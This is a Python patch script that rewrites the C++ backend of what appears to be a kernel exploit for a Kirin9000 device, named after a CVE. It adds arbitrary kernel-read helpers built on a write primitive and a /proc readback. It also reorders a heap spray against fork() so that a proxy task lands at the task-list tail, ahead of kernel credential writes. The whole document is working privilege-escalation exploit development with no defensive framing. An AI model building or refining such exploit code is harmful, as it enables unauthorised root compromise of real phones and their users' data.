#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Split kread32 into plant/fetch and reorder the proxy path:

    plant(init_task+0x540)   # one write; its spray is what moves the list tail
    fork()                   # proxy becomes the tail *after* the spray
    lo = fetch()             # instant read, tail is still our proxy
    for hi in {80,82,83,81}: cred write + free /proc verify

Before this, the fork happened before the plant, so the ~1.5 s spray created
other tasks in between and the tail was never ours.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

# 1. add plant/fetch helpers right before kread32
ANCHOR = '            const auto kread32 = [&](uintptr_t addr) -> uint32_t {'
assert ANCHOR in s
HELPERS = '''            /* Split kread: the plant is the expensive, tail-disturbing part;
             * the fetch is an instant /proc read of whatever the data pointer
             * currently targets. */
            const auto kread_plant = [&](uintptr_t addr) -> bool {
                return l5_write(pool_data_slot, addr, "kread: plant") != 0;
            };
            const auto kread_fetch = [&](void) -> uint32_t {
                char b[32] = {0};
                const int f = open("/proc/sys/kernel/random/poolsize",
                                   O_RDONLY | O_CLOEXEC);
                if (f < 0) return 0xffffffffU;
                const ssize_t g = read(f, b, sizeof(b) - 1);
                close(f);
                if (g <= 0) return 0xffffffffU;
                return static_cast<uint32_t>(static_cast<int32_t>(strtol(b, nullptr, 10)));
            };
'''
s = s.replace(ANCHOR, HELPERS + ANCHOR, 1)

# 2. proxy block: plant -> fork -> fetch
OLD = '''                const pid_t px = fork();
                if (px == 0) {
                    for (;;) pause();
                }
                if (px > 0) {
                    const uintptr_t it = ghostlock::profile::slide_init_task();
                    const uint32_t lo = kread32(it + 0x540);'''
NEW = '''                const uintptr_t it = ghostlock::profile::slide_init_task();
                /* plant first: its spray is what churns the task list */
                const bool planted = kread_plant(it + 0x540);
                const pid_t px = fork();
                if (px == 0) {
                    for (;;) pause();
                }
                if (px > 0) {
                    const uint32_t lo = planted ? kread_fetch() : 0xffffffffU;'''
assert OLD in s
s = s.replace(OLD, NEW, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('proxy path now: plant -> fork -> fetch')
